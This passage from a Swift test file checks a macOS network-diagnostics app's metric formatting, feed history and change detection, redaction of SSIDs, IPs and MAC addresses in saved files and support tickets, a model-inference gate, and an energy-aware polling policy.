        snap.transport = .wifi
        snap.ip = "192.168.1.42"
        snap.router = "192.168.1.1"
        snap.internetPing = PingStats(sent: 3, received: 3, minMs: 18, avgMs: 20, maxMs: 22, stddevMs: 1)
        snap.dnsSystemMs = 15.0
        snap.resolver = ResolverContext(systemDNSLatencyMs: 15.0)
        snap.webReachable = true
        HealthGrader.grade(&snap)

        let tiles = QualitativeMetricsFormatter.tiles(for: snap, isScanning: false)
        #expect(tiles.count == 4)
        for t in tiles {
            #expect(!t.value.contains("dBm"))
            #expect(!t.value.contains("ICMP"))
            #expect(!t.value.contains("PHY"))
            #expect(!t.value.contains("ms"))
            #expect(!t.subtext.contains("dBm"))
            #expect(!t.subtext.contains("ICMP"))
            #expect(!t.subtext.contains("PHY"))
        }
    }

    @Test("3. QualitativeMetricsFormatter.friendlyHeadline covers good, captive, offline, and fair grades")
    func testQualitativeFriendlyHeadline() {
        var snap = HealthSnapshot()
        snap.grade = .good
        #expect(!QualitativeMetricsFormatter.friendlyHeadline(for: snap).isEmpty)
        snap.grade = .captive
        #expect(QualitativeMetricsFormatter.friendlyHeadline(for: snap).lowercased().contains("sign"))
        snap.grade = .offline
        #expect(QualitativeMetricsFormatter.friendlyHeadline(for: snap).lowercased().contains("connected"))
        snap.grade = .fair
        #expect(!QualitativeMetricsFormatter.friendlyHeadline(for: snap).isEmpty)
    }
}

@Suite("Activity Feed History & Change Detection Tests")
struct ActivityFeedTests {
    @Test("1. FeedHistoryPolicy.prepend places newest at index 0 and trims at maxCount")
    func testFeedHistoryPrependAndCap() {
        var list = ["a", "b", "c"]
        list = FeedHistoryPolicy.prepend("d", to: list, maxCount: 3)
        #expect(list == ["d", "a", "b"])
    }

    @Test("2. FeedHistoryPolicy.shouldRecordConnectionChange suppresses identical healthy ticks and records transitions")
    func testShouldRecordConnectionChange() {
        var s1 = HealthSnapshot()
        s1.transport = .wifi
        s1.interface = "en0"
        s1.grade = .good
        s1.headline = "All good"
        var w1 = WiFiLink()
        w1.ssid = "Home5G"
        s1.wifi = w1

        // Identical healthy tick -> false
        #expect(FeedHistoryPolicy.shouldRecordConnectionChange(previous: s1, current: s1).shouldRecord == false)

        // Grade drop -> true
        var s2 = s1
        s2.grade = .fair
        let drop = FeedHistoryPolicy.shouldRecordConnectionChange(previous: s1, current: s2)
        #expect(drop.shouldRecord == true)
        #expect(drop.title == "Connection Degraded")

        // Grade recovery -> true
        let rec = FeedHistoryPolicy.shouldRecordConnectionChange(previous: s2, current: s1)
        #expect(rec.shouldRecord == true)
        #expect(rec.title == "Connection Recovered")

        // SSID change -> true
        var s3 = s1
        var w3 = WiFiLink()
        w3.ssid = "OfficeWiFi"
        s3.wifi = w3
        let ssidChange = FeedHistoryPolicy.shouldRecordConnectionChange(previous: s1, current: s3)
        #expect(ssidChange.shouldRecord == true)
        #expect(ssidChange.title == "Switched Network")

        // Transport switch -> true
        var s4 = s1
        s4.transport = .wiredEthernet
        s4.interface = "en5"
        let transportChange = FeedHistoryPolicy.shouldRecordConnectionChange(previous: s1, current: s4)
        #expect(transportChange.shouldRecord == true)
        #expect(transportChange.title == "Switched Network")
    }

    @Test("3. ExperienceLevel.brandWordmark and ExperienceLevelCycler ping-pong sequence")
    func testExperienceLevelWordmarkAndCycler() {
        #expect(ExperienceLevel.beginner.brandWordmark == "netpilot")
        #expect(ExperienceLevel.beginner.brandWordmark == "netpilot")
        #expect(ExperienceLevel.professional.brandWordmark == "NETPILOT")
        #expect(ExperienceLevel.professional.brandWordmark == "NETPILOT")

        var cycler = ExperienceLevelCycler(level: .beginner)
        let seq = (0..<5).map { _ in cycler.advance() }
        #expect(seq == [.professional, .beginner, .professional, .beginner, .professional])
        #expect(seq.map(\.brandWordmark) == ["NETPILOT", "netpilot", "NETPILOT", "netpilot", "NETPILOT"])

        cycler.select(.professional)
        #expect(cycler.advance() == .beginner)
        #expect(cycler.advance() == .professional)

        #expect(FeedHistoryPolicy.maxEntries >= 150)
        #expect(FeedCategory.allCases.contains(.metrics))
    }
}

@Suite("Feed History Persistence & Redaction Tests")
struct FeedHistoryPersistenceTests {
    @Test("1. FeedHistoryStore round-trips records, caps at 150, enforces 0o600, and scrubs sensitive data")
    func testFeedHistoryStoreRoundTripCapPermissionsAndRedaction() async throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("np-feed-test-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let url = dir.appendingPathComponent("feed_history.json")
        let store = FeedHistoryStore(storageURL: url)

        var records: [PersistedFeedRecord] = [
            PersistedFeedRecord(kind: .metricsSample, networkLabel: "SecretHomeWiFi", title: "Good", summary: "192.168.1.42 ok, 1.1.1.1 ok"),
            PersistedFeedRecord(kind: .afmAnswer, networkLabel: "SecretHomeWiFi", title: "AFM", summary: "ok", question: "Path /Users/alice/.netpilot", answer: "Check aa:bb:cc:dd:ee:ff"),
            PersistedFeedRecord(kind: .speedTest, networkLabel: "SecretHomeWiFi", title: "Speed", summary: "250 RPM", dlMbps: 120, ulMbps: 40, rpm: 250, bufferbloatLikely: false),
            PersistedFeedRecord(kind: .modeChanged, networkLabel: "SecretHomeWiFi", title: "View", summary: "netpilot -> netPILOT", fromLevelRaw: 0, toLevelRaw: 1)
        ]
        for i in 0..<166 {
            records.append(PersistedFeedRecord(kind: .connectionEvent, networkLabel: "SecretHomeWiFi", title: "Event \(i)", summary: "Detail"))
        }

        await store.save(records, redact: true)
        let loaded = await store.load()
        #expect(loaded.count == 150)

        let attrs = try FileManager.default.attributesOfItem(atPath: url.path)
        let perms = (attrs[.posixPermissions] as? NSNumber)?.intValue
        #expect(perms == 0o600)

        let raw = try String(contentsOf: url, encoding: .utf8)
        #expect(!raw.contains("SecretHomeWiFi"))
        #expect(!raw.contains("192.168.1.42"))
        #expect(!raw.contains("aa:bb:cc:dd:ee:ff"))
        #expect(!raw.contains("alice"))
        #expect(raw.contains("1.1.1.1"))

        await store.clear()
        let afterClear = await store.load()
        #expect(afterClear.isEmpty)
    }

    @Test("2. FeedHistoryStore handles corrupt JSON gracefully without crashing")
    func testFeedHistoryStoreCorruptJSON() async throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("np-feed-corrupt-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        let url = dir.appendingPathComponent("feed_history.json")
        try Data("{not valid json".utf8).write(to: url)

        let store = FeedHistoryStore(storageURL: url)
        let loaded = await store.load()
        #expect(loaded.isEmpty)
    }

    @Test("3. PacketPathHop maps degraded signals to the right hop and adapts labels by ExperienceLevel")
    func testPacketPathHopHealthAndLabels() {
        var snap = HealthSnapshot()
        snap.transport = .wifi
        snap.webReachable = true
        #expect(PacketPathHop.healthStatus(for: .localLink, snapshot: snap, signals: [.wifiWeakSignal]) == .poor)
        #expect(PacketPathHop.healthStatus(for: .localNetwork, snapshot: snap, signals: [.gatewayUnreachable]) == .poor)
        #expect(PacketPathHop.healthStatus(for: .internetEdge, snapshot: snap, signals: [.dnsResolutionFailed]) == .poor)
        #expect(PacketPathHop.healthStatus(for: .internetEdge, snapshot: snap, signals: [.externalPacketLoss]) == .fair)
        snap.webReachable = false
        #expect(PacketPathHop.healthStatus(for: .appsAndProbes, snapshot: snap, signals: []) == .poor)

        #expect(PacketPathHop.localDevice.label(for: .beginner) == "Your Mac")
        #expect(PacketPathHop.localNetwork.label(for: .professional) == "Gateway / LAN")
    }
}

@Suite("AFM Hardening, Gate, Classifier & Incident Extensions Tests")
struct AFMHardeningTests {
    @Test("1. AFMInferenceGate lease release prevents spurious gate_busy on back-to-back calls")
    func testAFMInferenceGateLeaseOrdering() async {
        let gate = AFMInferenceGate()
        let r1 = await gate.withLease(priority: .interactive, waitUpTo: .milliseconds(200), deadline: 2.0) { "ok1" }
        #expect(r1.value == "ok1")
        #expect(r1.gateBusy == false)

        let r2 = await gate.withLease(priority: .interactive, waitUpTo: .milliseconds(200), deadline: 2.0) { "ok2" }
        #expect(r2.value == "ok2")
        #expect(r2.gateBusy == false)
    }

    @Test("2. HealthSnapshot.effectiveDNSLatencyMs prefers resolver.systemDNSLatencyMs over dnsSystemMs")
    func testEffectiveDNSLatencyMs() {
        var snap = HealthSnapshot()
        snap.dnsSystemMs = 120.0
        #expect(snap.effectiveDNSLatencyMs == 120.0)
        snap.resolver = ResolverContext(systemDNSLatencyMs: 14.5)
        #expect(snap.effectiveDNSLatencyMs == 14.5)
    }

    @Test("3. AFMErrorClassifier maps nil error to timeout and generic errors cleanly")
    func testAFMErrorClassifier() {
        #expect(AFMErrorClassifier.classify(nil).errorKind == "timeout")
        let err = NSError(domain: "test", code: 1, userInfo: [NSLocalizedDescriptionKey: "Request timed out"])
        #expect(AFMErrorClassifier.classify(err).errorKind == "timeout")
    }

    @Test("4. IncidentHistoryAggregator aggregates flaps, DNS slowdowns, and fixes")
    func testIncidentHistoryAggregator() {
        let events = [
            "{\"event\":\"Connection Degraded\"}",
            "{\"event\":\"triage\",\"signal\":\"dnsHighLatency\"}",
            "{\"event\":\"fix_verified\"}"
        ]
        let digest = IncidentHistoryAggregator.aggregate(events: events, windowLabel: "1h")
        #expect(digest.totalEvents == 3)
        #expect(digest.flapCount == 1)
        #expect(digest.dnsSlowCount == 1)
        #expect(digest.fixCount == 1)
    }

    @Test("5. generateEscalationTicket scrubs SSID, MAC, and private IP")
    func testGenerateEscalationTicketRedaction() async {
        var snap = HealthSnapshot()
        snap.transport = .wifi
        snap.ip = "192.168.1.42"
        snap.routerMAC = "aa:bb:cc:dd:ee:ff"
        var w = WiFiLink()
        w.ssid = "SecretHomeWiFi"
        snap.wifi = w
        let ticket = await NetPilotAFMExtensions.generateEscalationTicket(snapshot: snap, assessment: nil, events: [], style: .ispSupport)
        #expect(!ticket.contains("SecretHomeWiFi"))
        #expect(!ticket.contains("192.168.1.42"))
        #expect(!ticket.contains("aa:bb:cc:dd:ee:ff"))
    }
}

@Suite("Adaptive & Elastic Energy Polling Policy Tests")
struct AdaptivePollingPolicyTests {
    @Test("1. Display/system sleep pauses polling completely")
    func testSleepPausesPolling() {
        let d = AdaptivePollingPolicy.decide(PollingContext(isDisplayAsleep: true, isAppActive: true, isWindowVisible: true))
        #expect(d.intervalSeconds == nil)
        #expect(d.mode == .pausedAsleep)
    }

    @Test("2. Busy state pauses polling")
    func testBusyPausesPolling() {
        let d = AdaptivePollingPolicy.decide(PollingContext(isBusy: true))
        #expect(d.intervalSeconds == nil)
        #expect(d.mode == .pausedBusy)
    }

    @Test("3. Passive background mode scales AC -> Battery -> Low Power")
    func testPassiveBackgroundMode() {
        let ac = AdaptivePollingPolicy.decide(PollingContext(isAppActive: false, isWindowVisible: true, isOnBattery: false, isLowPowerMode: false))
        #expect(ac.intervalSeconds == 60)
        #expect(ac.toleranceSeconds == 15)
        #expect(ac.mode == .passiveBackground)

        let bat = AdaptivePollingPolicy.decide(PollingContext(isAppActive: true, isWindowVisible: false, isOnBattery: true, isLowPowerMode: false))
        #expect(bat.intervalSeconds == 120)
        #expect(bat.toleranceSeconds == 30)
        #expect(bat.mode == .passiveBackground)

        let lpm = AdaptivePollingPolicy.decide(PollingContext(isAppActive: false, isWindowVisible: false, isOnBattery: true, isLowPowerMode: true))
        #expect(lpm.intervalSeconds == 180)
        #expect(lpm.toleranceSeconds == 45)
        #expect(lpm.mode == .lowPowerPassive)
    }

    @Test("4. Active focused mode scales AC -> Battery -> Low Power")
    func testActiveFocusedMode() {
        let ac = AdaptivePollingPolicy.decide(PollingContext(isAppActive: true, isWindowVisible: true, isOnBattery: false, isLowPowerMode: false))
        #expect(ac.intervalSeconds == 15)
        #expect(ac.toleranceSeconds == 4)
        #expect(ac.mode == .activeFocused)

        let bat = AdaptivePollingPolicy.decide(PollingContext(isAppActive: true, isWindowVisible: true, isOnBattery: true, isLowPowerMode: false))
        #expect(bat.intervalSeconds == 30)
        #expect(bat.toleranceSeconds == 8)
        #expect(bat.mode == .activeFocused)

        let lpm = AdaptivePollingPolicy.decide(PollingContext(isAppActive: true, isWindowVisible: true, isOnBattery: true, isLowPowerMode: true))
        #expect(lpm.intervalSeconds == 60)
        #expect(lpm.toleranceSeconds == 15)
        #expect(lpm.mode == .activeFocused)
    }

    @Test("5. Elastic review hold eases 60s -> 45s -> active without speeding up Low Power")
    func testElasticReviewHold() {
        let hold1 = AdaptivePollingPolicy.decide(PollingContext(secondsSinceInteractiveAction: 10))
        #expect(hold1.intervalSeconds == 60)
        #expect(hold1.mode == .reviewHold)

        let hold2 = AdaptivePollingPolicy.decide(PollingContext(secondsSinceInteractiveAction: 75))
        #expect(hold2.intervalSeconds == 45)
        #expect(hold2.mode == .reviewHold)

        let resumed = AdaptivePollingPolicy.decide(PollingContext(secondsSinceInteractiveAction: 130))
        #expect(resumed.intervalSeconds == 15)
        #expect(resumed.mode == .activeFocused)

        let lpmHold = AdaptivePollingPolicy.decide(PollingContext(isLowPowerMode: true, secondsSinceInteractiveAction: 75))
        #expect(lpmHold.intervalSeconds == 60)
        #expect(lpmHold.mode == .reviewHold)
    }

    @Test("6. Focus catch-up guard respects review hold and 20s freshness")
    func testFocusCatchUpGuard() {
        let now = Date()
        #expect(AdaptivePollingPolicy.shouldTriggerCatchUpOnFocus(lastSnapshotAt: nil, secondsSinceInteractiveAction: nil, now: now) == false)
        #expect(AdaptivePollingPolicy.shouldTriggerCatchUpOnFocus(lastSnapshotAt: now.addingTimeInterval(-45), secondsSinceInteractiveAction: nil, now: now) == true)
        #expect(AdaptivePollingPolicy.shouldTriggerCatchUpOnFocus(lastSnapshotAt: now.addingTimeInterval(-45), secondsSinceInteractiveAction: 30, now: now) == false)
        #expect(AdaptivePollingPolicy.shouldTriggerCatchUpOnFocus(lastSnapshotAt: now.addingTimeInterval(-10), secondsSinceInteractiveAction: nil, now: now) == false)
    }
}
